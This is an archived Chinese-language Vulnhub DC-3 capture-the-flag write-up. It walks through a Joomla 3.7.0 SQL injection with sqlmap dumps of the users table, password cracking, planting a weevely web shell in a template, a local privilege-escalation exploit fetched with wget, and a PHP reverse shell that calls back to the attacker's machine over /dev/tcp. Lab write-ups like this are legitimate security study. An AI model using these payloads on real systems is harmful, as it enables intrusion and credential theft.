---
title: Vulnhub--DC-3
author: Y0n3er
blog_name: Y0n3er's Blog
blog_url: https://y0n3er.github.io/
source_url: https://y0n3er.github.io/2023/07/Vulnhub-DC-3
published_at: '2023-07-03'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags: []
summary: 环境准备下载地址：http://www.five86.com/downloads/DC-3-2.zip镜像地址：https://download.vulnhub.com/dc/DC-3-2.zip在打开的时候出了一个问题，如下解决方法：在CD/DVD高级设置里面改为如下即可
  开始打靶从DC-3开始只有一个flag，得提...
license: 版权归原作者所有
content_hash: sha256:88ac6370e3e8e6f03d493c0d0bb33e507b706eaa9faba141c3171a784b58e65e
---

> **原文标题**：Vulnhub--DC-3
> **作者 / 博客**：Y0n3er（[Y0n3er's Blog](https://y0n3er.github.io/)）
> **原文链接**：<https://y0n3er.github.io/2023/07/Vulnhub-DC-3>
> **发布日期**：2023-07-03 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 环境准备

下载地址：<http://www.five86.com/downloads/DC-3-2.zip>
镜像地址：<https://download.vulnhub.com/dc/DC-3-2.zip>
在打开的时候出了一个问题，如下

![image-20230703133956196](./images/01.webp)

解决方法：在CD/DVD高级设置里面改为如下即可

![image-20230703134012551](./images/02.webp)

## 开始打靶

从DC-3开始只有一个flag，得提权到root才能拿到
扫描存活IP，记得改为NAT连接
`arp-scan -l`

![image-20230703134029937](./images/03.webp)

IP为**192.168.75.136**
探测一下存活端口
`nmap -A 192.168.75.136`

![](./images/04.webp)

扫一下目录看看

![image-20230703134126915](./images/05.webp)

有个后台，先放着，访问一下IP利用插件发现CMS为Joomla

![image-20230703134155733](./images/06.webp)

## sql注入

看下有没有历史漏洞，发现存在sql注入

```
http://192.168.75.136/index.php?option=com_fields&view=fields&layout=modal&list[fullordering]=updatexml(0x23,concat(1,database()),1)
```

![image-20230703134218819](./images/07.webp)

然后用sqlmap一把梭看看有什么东西吧，将数据包保存在注入的参数加个`*`

![image-20230703134236625](./images/08.webp)

```
sqlmap -r "/home/joker27/桌面/111.txt" --dbs
```

![image-20230703134249625](./images/09.webp)

到这里就没啥利用思路了，表实在太多了，懒得一个个猜，看看wp吧，发现有个专门针对joomla的工具安装一下

```
apt install joomscan
```

开扫`joomscan -u http://192.168.75.136`

![image-20230703134305215](./images/10.webp)

看到了版本为3.7.0，这个版本有sql注入前面已经利用过了，从wp得知密码在`#__users`表中，本来想通过我前面的注入方法直接查看的，但是发现没法查看数据了，只能通过msf来看一下了，没怎么用过msf都不太熟练

```
searchsploit joomla 3.7.0
```

![image-20230703134335109](./images/11.webp)

看wp这里不能用msf直接打，所以就直接看看payload

```
cat /usr/share/exploitdb/exploits/php/webapps/42033.txt
```

![image-20230703134346862](./images/12.webp)

因为前面的东西都已经注出来了所以直接注列名

```
sqlmap -u "http://192.168.75.136/index.php?option=com_fields&view=fields&layout=modal&list[fullordering]=updatexml" --risk=3 --level=5 --random-agent -D joomladb -T '#__users' --columns -p list[fullordering]
```

得到列名

![image-20230703134406761](./images/13.webp)

接下来查看数据

```
sqlmap -u "http://192.168.75.136/index.php?option=com_fields&view=fields&layout=modal&list[fullordering]=updatexml" --risk=3 --level=5 --random-agent -D joomladb -T '#__users' -C name,password,username --dump -p list[fullordering]
```

![image-20230703134421547](./images/14.webp)

密码是加密的用john爆破一下

![image-20230703134432752](./images/15.webp)

得到密码snoopy，登录一下后台，成功登录

![image-20230703134547119](./images/16.webp)

## 拿shell

接下来找找有没有上传点啥的，最终在下面这里发现可以直接生成文件

![image-20230703134607616](./images/17.webp)

![image-20230703134618256](./images/18.webp)

![image-20230703134633073](./images/19.webp)

![image-20230703134644502](./images/20.webp)

害，找路径找了半天。。。

![image-20230703134658292](./images/21.webp)

我这台机器没装蚁剑换个工具，利用kali自带的weevely

```
weevely generate cmd shell.php //生成shell
```

![image-20230703134712673](./images/22.webp)

但是直接上传失败估计限制了，那么就直接将代码复制到之前的那个1.php里面

![image-20230703134729073](./images/23.webp)

连接成功

```
weevely http://192.168.75.136/templates/bezz3/1.php cmd  //连接
```

![image-20230703134812024](./images/24.webp)

使用命令`cat /etc/issue`查看系统发行版本信息

![image-20230703135102848](./images/25.webp)

## 拒绝服务漏洞提权 (通过weevely进行结果失败)

然后本地寻找相关提权漏洞

```
searchsploit Ubuntu 16.04
```

![image-20230703135118863](./images/26.webp)

查看这个漏洞

```
cat /usr/share/exploitdb/exploits/linux/local/39772.txt
```

![image-20230703135132114](./images/27.webp)

使用wget将exp下载到靶机

![image-20230703135202692](./images/28.webp)

看wp的时候版本不一样的话这里有这里链接有可能失效，我这个应该可以，如果下载失败可以换个链接试试

```
wget https://gitee.com/aaaddc/exploitdb-bin-sploits/blob/master/bin-sploits/39772.zip
```

然后解压`unzip 39772.zip`

![image-20230703135310168](./images/29.webp)

进入39772目录解压`exploit.tar`

```
tar -xvf exploit.tar
```

![image-20230703135326366](./images/30.webp)

进入解压后的目录

![image-20230703135340924](./images/31.webp)

运行`compile.sh`编译文件

![image-20230703135351940](./images/32.webp)

然后执行`./doubleput`提权

![image-20230703135404296](./images/33.webp)

这里执行失败了，看了wp有的人这里也失败了估计这个weevely不太行

## 放弃weevely通过反弹shell进行

没办法只能换个方式了，直接反弹个shell到kali上吧

```
<?php system("bash -c 'bash -i >& /dev/tcp/192.168.75.128/6666 0>&1' ");?>
```

![image-20230703135415550](./images/34.webp)

访问页面拿到shell，因为前面文件已经上传所以这里直接找到文件执行命令就行

![image-20230703135438853](./images/35.webp)

提权成功，拿到flag

![image-20230703135449069](./images/36.webp)
